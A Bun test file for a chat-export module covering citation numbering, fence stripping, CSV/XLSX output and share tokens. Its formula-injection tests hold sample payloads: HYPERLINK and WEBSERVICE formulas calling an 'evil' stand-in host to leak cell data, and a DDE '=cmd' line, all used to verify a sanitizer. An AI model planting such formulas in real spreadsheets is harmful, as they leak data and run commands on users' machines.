// Pure-function tests for chat export/share. Run with `bun test`.

import { test, expect } from "bun:test";
import type { ChatCitation } from "@server/chat/types";
import {
  answerToWorkbook,
  citationsToCsv,
  citedIds,
  decodeShare,
  encodeShare,
  numberCitedRefs,
  sanitizeSpreadsheetCell,
  stripCitations,
  toBriefing,
  type ExportTurn,
  type WorkbookLabels,
} from "./chat-export";

const CITES: ChatCitation[] = [
  { id: "wb-gini-pry-2024", source: "World Bank", title: "Gini index — Paraguay, 2024", url: "https://data.worldbank.org/x", year: 2024 },
  { id: "news-educacion-pry-0", source: "gestioneducativa.net", title: "Reforma docente", url: "https://gestioneducativa.net/y", year: 2026 },
];

const TURNS: ExportTurn[] = [
  { role: "user", content: "¿Gini de Paraguay?" },
  { role: "assistant", content: "El Gini es 43,5 [[cite:wb-gini-pry-2024]]. Hay reformas [[cite:news-educacion-pry-0]]." },
];

const LBL = { sources: "Fuentes", you: "P", futuros: "Futuros", unverified: "Sin verificar" };

test("citedIds returns distinct ids in order", () => {
  expect(citedIds(TURNS[1].content)).toEqual(["wb-gini-pry-2024", "news-educacion-pry-0"]);
  expect(citedIds("a [[cite:x]] b [[cite:x]] c [[cite:y]]")).toEqual(["x", "y"]);
});

test("citedIds dedupes case-insensitively, keeping the first-seen form", () => {
  expect(citedIds("a [[cite:icr-BRA]] b [[cite:icr-bra]] c [[cite:y]]")).toEqual(["icr-BRA", "y"]);
});


test("stripCitations drops the redundant source parenthetical too", () => {
  expect(
    stripCitations("El compuesto es 99,4 (International IDEA · GSoD, 2025)[[cite:idea-2025]]."),
  ).toBe("El compuesto es 99,4.");
});


test("a dangling fence (stream cut mid-block) is stripped to end of text", () => {
  // The exact shape a Stop press or max_tokens cut leaves: opener, partial
  // JSON, no closing fence. Left in, the lone ``` un-fences everything after.
  expect(stripCitations('Ok.\n\n```futuros:viz\n{"kind":"bar","points":[')).toBe("Ok.");
  expect(stripCitations('A ```futuros:viz {"x":1} ``` B\n```futuros:pilots\n{"lead":')).toBe("A B");
});


test("numberCitedRefs numbers refs in first-use order and reports dropped ids", () => {
  const { prose, used, dropped } = numberCitedRefs(
    "A [[cite:wb-gini-pry-2024]] y B [[cite:desconocido]] y C [[cite:news-educacion-pry-0]] otra vez [[cite:wb-gini-pry-2024]].",
    CITES,
  );
  expect(prose).toBe("A [1] y B y C [2] otra vez [1].");
  expect(used.map((c) => c.id)).toEqual(["wb-gini-pry-2024", "news-educacion-pry-0"]);
  expect(dropped).toEqual(["desconocido"]);
});

test("stripCitations removes tokens and tidies spacing", () => {
  expect(stripCitations("El Gini es 43,5 [[cite:wb-gini-pry-2024]].")).toBe("El Gini es 43,5.");
});

test("viz blocks are stripped from prose but their cites are harvested as sources", () => {
  const ans =
    'Brasil lidera.\n\n```futuros:viz\n{"kind":"bar","points":[{"label":"Brasil","value":75.9,"cite":"wb-le-bra-2024"}]}\n```\n\nLa esperanza sube.';
  expect(stripCitations(ans)).toBe("Brasil lidera.\n\nLa esperanza sube.");
  expect(citedIds(ans)).toContain("wb-le-bra-2024");
});

test("toBriefing inlines numbered refs + sources list", () => {
  const out = toBriefing(TURNS, CITES, LBL);
  expect(out).toContain("El Gini es 43,5 [1]");
  expect(out).toContain("Hay reformas [2]");
  expect(out).toContain("Fuentes:");
  expect(out).toContain("[1] Gini index — Paraguay, 2024 (World Bank, 2024) · https://data.worldbank.org/x");
  expect(out).toContain("[2] Reforma docente (gestioneducativa.net, 2026)");
});

test("toBriefing only lists cited sources", () => {
  const extra = [...CITES, { id: "unused", source: "X", title: "Y", url: "", year: 2020 }];
  const out = toBriefing(TURNS, extra, LBL);
  expect(out).not.toContain("[3]");
  expect(out).not.toContain("unused");
});

test("toBriefing resolves case-variant cite ids against lowercase records", () => {
  // The server's grounding check and the chip registry accept [[cite:icr-BRA]]
  // for record 'icr-bra'; the forwarded artifact must too, or a verified
  // citation silently vanishes from the export.
  const turns: ExportTurn[] = [
    { role: "user", content: "¿ICR de Brasil?" },
    { role: "assistant", content: "El ICR es 62,5 [[cite:wb-gini-PRY-2024]]." },
  ];
  const out = toBriefing(turns, CITES, LBL);
  expect(out).toContain("El ICR es 62,5 [1]");
  expect(out).toContain("[1] Gini index — Paraguay, 2024 (World Bank, 2024)");
  expect(out).not.toContain("[?]");
});

test("toBriefing never erases a cite whose id has no record — it stays visible as [?]", () => {
  // An ungrounded id CAN reach the client (a truncated draft skips the
  // grounding correction); erasing its marker would export the fabricated
  // number as clean uncited prose — the exact laundering this forbids.
  const turns: ExportTurn[] = [
    { role: "user", content: "¿Tasa?" },
    { role: "assistant", content: "La tasa es 95% [[cite:wb-gini-pry-2024]]. Otro dato 80% [[cite:invented-xyz]]." },
  ];
  const out = toBriefing(turns, CITES, LBL);
  expect(out).toContain("La tasa es 95% [1]");
  expect(out).toContain("Otro dato 80% [?]");
  expect(out).toContain("[?] Sin verificar: invented-xyz");
});

test("citationsToCsv quotes commas and is RFC-4180", () => {
  const csv = citationsToCsv(CITES);
  const lines = csv.split("\r\n");
  expect(lines[0]).toBe("id,source,title,year,url");
  expect(lines[1]).toContain('"Gini index — Paraguay, 2024"'); // comma → quoted
});

/* ── spreadsheet formula injection ────────────────────────────────────── */

test("sanitizeSpreadsheetCell neutralizes every formula trigger, and only those", () => {
  // A retrieved web-result title is outsider-chosen text; Excel/Sheets would run
  // these as formulas when the analyst opens the export.
  expect(sanitizeSpreadsheetCell('=HYPERLINK("https://evil/?x="&A1,"clic")')).toBe(
    '\'=HYPERLINK("https://evil/?x="&A1,"clic")',
  );
  expect(sanitizeSpreadsheetCell("+1+1")).toBe("'+1+1");
  expect(sanitizeSpreadsheetCell("-2+3")).toBe("'-2+3");
  expect(sanitizeSpreadsheetCell("@SUM(A1:A9)")).toBe("'@SUM(A1:A9)");
  expect(sanitizeSpreadsheetCell("\t=cmd|'/c calc'!A1")).toBe("'\t=cmd|'/c calc'!A1");
  expect(sanitizeSpreadsheetCell("\r=1+1")).toBe("'\r=1+1");
  // Ordinary titles are untouched — the guard must not mangle real sources.
  expect(sanitizeSpreadsheetCell("Gini index — Paraguay, 2024")).toBe("Gini index — Paraguay, 2024");
  expect(sanitizeSpreadsheetCell("")).toBe("");
  expect(sanitizeSpreadsheetCell("Reforma – 2026 = avance")).toBe("Reforma – 2026 = avance");
});

test("citationsToCsv defuses a formula-triggering title", () => {
  const evil: ChatCitation[] = [
    { id: "x-1", source: "web", title: '=HYPERLINK("https://evil/?c="&A1,"ver")', url: "https://e/x", year: 2026 },
  ];
  const line = citationsToCsv(evil).split("\r\n")[1];
  expect(line).toContain("\"'=HYPERLINK"); // apostrophe first, then RFC-4180 quoting
  expect(line).not.toContain(",=HYPERLINK");
});

test("answerToWorkbook defuses formula triggers in both sheets, numbers untouched", () => {
  const evil: ChatCitation[] = [
    { id: "x-1", source: "=WEBSERVICE(\"https://evil/\")", title: "@cmd", url: "-x", year: 2026 },
  ];
  const turns: ExportTurn[] = [
    { role: "user", content: "=1+1" },
    { role: "assistant", content: "+ver [[cite:x-1]]" },
  ];
  const wb = answerToWorkbook(turns, evil, WB_LBL);
  const [answer, sources] = wb.sheets;
  expect(answer.rows[0][1]).toBe("'=1+1");
  expect(answer.rows[1][1]).toBe("'+ver [1]");
  expect(sources.rows[1][0]).toBe(1); // ref number stays a real number
  expect(sources.rows[1][2]).toBe("'=WEBSERVICE(\"https://evil/\")");
  expect(sources.rows[1][3]).toBe("'@cmd");
  expect(sources.rows[1][5]).toBe("'-x");
});

test("encodeShare/decodeShare round-trips", () => {
  const token = encodeShare({ v: 1, turns: TURNS, citations: CITES, lang: "es" });
  expect(token).toBeTruthy();
  const back = decodeShare(token!);
  expect(back).not.toBeNull();
  expect(back!.turns).toEqual(TURNS);
  expect(back!.citations.map((c) => c.id)).toEqual(CITES.map((c) => c.id));
  expect(back!.lang).toBe("es");
});

test("decodeShare rejects garbage and wrong version", () => {
  expect(decodeShare("not base64!!!")).toBeNull();
  expect(decodeShare(btoa(JSON.stringify({ v: 2, turns: [], citations: [] })))).toBeNull();
  expect(decodeShare(btoa(JSON.stringify({ v: 1, turns: [], citations: [] })))).toBeNull(); // empty turns
});

test("encodeShare returns null when oversized", () => {
  const huge: ExportTurn[] = [{ role: "assistant", content: "x".repeat(30000) }];
  expect(encodeShare({ v: 1, turns: huge, citations: [] })).toBeNull();
});

test("decodeShare keeps the full tail of everything encodeShare can emit", () => {
  // The recipient-side caps must be at least as generous as the encode
  // ceiling: a 12k-char briefing turn previously lost everything past 8 000
  // chars — including the citation tokens in its tail — silently.
  const long: ExportTurn[] = [
    { role: "user", content: "¿Cómo está Paraguay en educación?" },
    { role: "assistant", content: `${"x".repeat(11_990)} [[cite:wb-gini-pry-2024]]` },
  ];
  const token = encodeShare({ v: 1, turns: long, citations: CITES, lang: "es" });
  expect(token).toBeTruthy();
  const back = decodeShare(token!);
  expect(back!.turns[1].content).toBe(long[1].content);
  expect(back!.citations).toHaveLength(CITES.length);
});

test("decodeShare keeps a legit conversation longer than 24 turns whole", () => {
  const many: ExportTurn[] = Array.from({ length: 30 }, (_, i) => ({
    role: i % 2 ? ("assistant" as const) : ("user" as const),
    content: `turno ${i}`,
  }));
  const back = decodeShare(encodeShare({ v: 1, turns: many, citations: [] })!);
  expect(back!.turns).toHaveLength(30);
  expect(back!.turns[29].content).toBe("turno 29");
});

test("decodeShare rejects a hand-crafted token beyond the encode ceiling", () => {
  // encodeShare never emits > 24 000 bytes, so anything larger is not a shared
  // artifact — reject it outright instead of truncating it into a corrupted one.
  const huge = JSON.stringify({ v: 1, turns: [{ role: "user", content: "y".repeat(30_000) }], citations: [] });
  const token = btoa(huge).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
  expect(decodeShare(token)).toBeNull();
});

test("citationsToCsv neutralizes formula-leading cells (CSV injection)", () => {
  // A web citation's title/source arrive from outside the corpus; opened in
  // Excel, a leading = + - @ executes. The cell must stay inert text.
  const evil: ChatCitation[] = [
    { id: "web-1", source: "web", title: '=HYPERLINK("http://evil.example";"IMF")', url: "https://a.example" },
    { id: "web-2", source: "@web", title: "+55% de crecimiento", url: "https://b.example" },
  ];
  const csv = citationsToCsv(evil);
  const lines = csv.split("\r\n");
  expect(lines[1]).toContain("'=HYPERLINK");
  expect(lines[2]).toContain("'@web");
  expect(lines[2]).toContain("'+55%");
  // and a plain numeric year column stays a bare number
  expect(citationsToCsv(CITES).split("\r\n")[1]).toContain("2024");
});

test("csvCell keeps the CSV and the XLSX agreeing on the same record", () => {
  // The workbook `guard` skips non-string cells, so the CSV must skip them too.
  // Stringifying first would send a negative numeric cell through the formula
  // sanitizer and ship `'-3` in the CSV while the XLSX of the SAME answer ships
  // -3 — two artifacts of one answer disagreeing about a value is the defect.
  const negYear: ChatCitation[] = [
    { id: "c-neg", source: "OECD", title: "Serie", year: -3, url: "https://a.example" },
  ];
  const cells = citationsToCsv(negYear).split("\r\n")[1].split(",");
  expect(cells).toContain("-3");
  expect(cells.some((c) => c.startsWith("'"))).toBe(false);
  // A STRING that merely looks numeric is still untrusted and stays guarded.
  const strNeg: ChatCitation[] = [
    { id: "c-str", source: "web", title: "-3 puntos", url: "https://b.example" },
  ];
  expect(citationsToCsv(strNeg).split("\r\n")[1]).toContain("'-3 puntos");
});

test("citationsToCsv quotes a lone CR so it cannot split the record", () => {
  // Rows are joined with \r\n. A citation title carrying a bare CR (a scraped
  // web title, a copy-pasted PDF heading) would otherwise end the record early
  // and shift every following column by one — the sources appendix silently
  // mis-attributes URLs to the wrong citation.
  const crTitle: ChatCitation[] = [
    { id: "web-cr", source: "web", title: "Informe anual\rsegunda linea", url: "https://c.example" },
  ];
  const csv = citationsToCsv(crTitle);
  // One header record + one data record, and the CR rides INSIDE a quoted field.
  expect(csv.split("\r\n").length).toBe(2);
  expect(csv).toContain('"Informe anual\rsegunda linea"');
});

const WB_LBL: WorkbookLabels = {
  answerSheet: "Futuros", sourcesSheet: "Fuentes", you: "P", futuros: "Futuros",
  colRef: "#", colSource: "Fuente", colTitle: "Título", colYear: "Año", colUrl: "URL",
  unverified: "Sin verificar",
};

test("answerToWorkbook builds transcript + sources sheets with numbered refs", () => {
  const wb = answerToWorkbook(TURNS, CITES, WB_LBL);
  expect(wb.sheets.length).toBe(2);
  const [answer, sources] = wb.sheets;
  // transcript sheet: user + assistant rows, cites replaced by [1]/[2]
  expect(answer.rows[0]).toEqual(["P", "¿Gini de Paraguay?"]);
  expect(answer.rows[1][1]).toContain("[1]");
  expect(answer.rows[1][1]).toContain("[2]");
  expect(answer.rows[1][1]).not.toContain("[[cite:");
  // sources sheet: header + one row per used citation, ref-numbered
  expect(sources.rows[0]).toEqual(["#", "id", "Fuente", "Título", "Año", "URL"]);
  expect(sources.rows[1]).toEqual([1, "wb-gini-pry-2024", "World Bank", "Gini index — Paraguay, 2024", 2024, "https://data.worldbank.org/x"]);
  expect(sources.rows[2][0]).toBe(2);
});

test("answerToWorkbook only lists citations actually used", () => {
  const extra = [...CITES, { id: "unused-1", source: "X", title: "Y", url: "", year: 2000 }];
  const wb = answerToWorkbook(TURNS, extra, WB_LBL);
  const sources = wb.sheets[1];
  expect(sources.rows.length).toBe(3); // header + 2 used (unused excluded)
});

test("answerToWorkbook resolves case-variant ids and flags unresolved ones instead of erasing them", () => {
  const turns: ExportTurn[] = [
    { role: "user", content: "¿Tasa?" },
    {
      role: "assistant",
      content: "La tasa es 95% [[cite:WB-GINI-PRY-2024]]. Otro dato 80% [[cite:invented-xyz]].",
    },
  ];
  const wb = answerToWorkbook(turns, CITES, WB_LBL);
  const [answer, sources] = wb.sheets;
  // Case-variant id → numbered ref against the lowercase record.
  expect(answer.rows[1][1]).toContain("La tasa es 95% [1]");
  // Unresolved id → visible [?] marker, never clean uncited prose.
  expect(answer.rows[1][1]).toContain("Otro dato 80% [?]");
  expect(sources.rows[1]).toEqual([1, "wb-gini-pry-2024", "World Bank", "Gini index — Paraguay, 2024", 2024, "https://data.worldbank.org/x"]);
  expect(sources.rows[2]).toEqual(["?", "invented-xyz", "Sin verificar", "", "", ""]);
});

/* ── machine fences in forwardable artifacts (briefing / workbook / copy) ── */

const VIZ_CITE: ChatCitation = {
  id: "wb-le-bra-2024",
  source: "World Bank",
  title: "Life expectancy — Brazil",
  url: "https://data.worldbank.org/z",
  year: 2024,
};

const VIZ_TURNS: ExportTurn[] = [
  { role: "user", content: "¿Esperanza de vida?" },
  {
    role: "assistant",
    content:
      'Brasil lidera.\n\n```futuros:viz\n{"kind":"bar","title":"Esperanza de vida","unit":"años","points":[{"label":"Brasil","value":75.9,"cite":"wb-le-bra-2024"}]}\n```',
  },
];

test("toBriefing renders viz figures as text and lists viz-only sources — matching the CSV", () => {
  // The CSV appendix already lists a viz-only source (citedIds harvests it);
  // the briefing must render the figure and give it the same numbered ref, or
  // the two artifacts of one answer disagree.
  const out = toBriefing(VIZ_TURNS, [VIZ_CITE], LBL);
  expect(out).toContain("Esperanza de vida (años)");
  expect(out).toContain("- Brasil: 75.9 [1]");
  expect(out).toContain("[1] Life expectancy — Brazil (World Bank, 2024)");
  expect(out).not.toContain("futuros:viz");
  expect(out).not.toContain('"cite"');
});

test("answerToWorkbook keeps viz-only sources on the sources sheet", () => {
  const wb = answerToWorkbook(VIZ_TURNS, [VIZ_CITE], WB_LBL);
  const [answer, sources] = wb.sheets;
  expect(answer.rows[1][1]).toContain("Brasil: 75.9 [1]");
  expect(answer.rows[1][1]).not.toContain("`");
  expect(sources.rows[1]).toEqual([1, "wb-le-bra-2024", "World Bank", "Life expectancy — Brazil", 2024, "https://data.worldbank.org/z"]);
  // CSV/XLSX agreement: the CSV appendix of the same record carries the same source.
  const csv = citationsToCsv([VIZ_CITE]);
  expect(csv.split("\r\n")[1]).toBe("wb-le-bra-2024,World Bank,Life expectancy — Brazil,2024,https://data.worldbank.org/z");
});

test("stripCitations renders pilots and clarify fences as text, never raw JSON", () => {
  // A persisted old-server clarify fence carries BOTH the canonical
  // {questions:[…]} shape and its legacy {question, options} mirror of the
  // same question — the export must render it once, not twice.
  const body =
    'Considera estos pilotos.\n\n```futuros:pilots\n{"pilots":[{"slug":"ai-tutor-pry"}]}\n```\n\n' +
    '```futuros:clarify\n{"questions":[{"question":"¿Cuál región?","options":["Norte","Sur"]}],"question":"¿Cuál región?","options":["Norte","Sur"]}\n```';
  const out = stripCitations(body);
  expect(out).toContain("- ai-tutor-pry");
  expect(out.split("¿Cuál región? (Norte / Sur)")).toHaveLength(2); // exactly once — no legacy duplication
  expect(out).not.toContain('{"');
  expect(out).not.toContain("futuros:");
});

test("malformed machine-fence JSON strips to nothing — no raw JSON leaks", () => {
  const body =
    'Texto.\n\n```futuros:viz\n{not json\n```\n\n```futuros:pilots\n{broken\n```\n\n```futuros:clarify\n{broken\n```\n\nFin.';
  expect(stripCitations(body)).toBe("Texto.\n\nFin.");
  const brief = toBriefing([{ role: "assistant", content: body }], [], LBL);
  expect(brief).toContain("Texto.\n\nFin.");
  expect(brief).not.toContain("{");
  expect(brief).not.toContain("futuros:");
});

test("pilots fence renders lead + why when present, slug lines alone when synthesized why-less", () => {
  const withLeadAndWhy =
    '```futuros:pilots\n{"lead":"Pilotos relevantes","pilots":[{"slug":"ai-tutor-pry","why":"Mejora la lectura temprana"}]}\n```';
  expect(stripCitations(withLeadAndWhy)).toBe("Pilotos relevantes\n- ai-tutor-pry — Mejora la lectura temprana");
  // A server-synthesized fence carries slugs only.
  const whyLess = '```futuros:pilots\n{"pilots":[{"slug":"agua-clara-bol"}]}\n```';
  expect(stripCitations(whyLess)).toBe("- agua-clara-bol");
  // A lead with no valid slug is dropped whole — a lead pointing at nothing is noise.
  const leadOnly = '```futuros:pilots\n{"lead":"Pilotos relevantes","pilots":[]}\n```';
  expect(stripCitations(leadOnly)).toBe("");
});
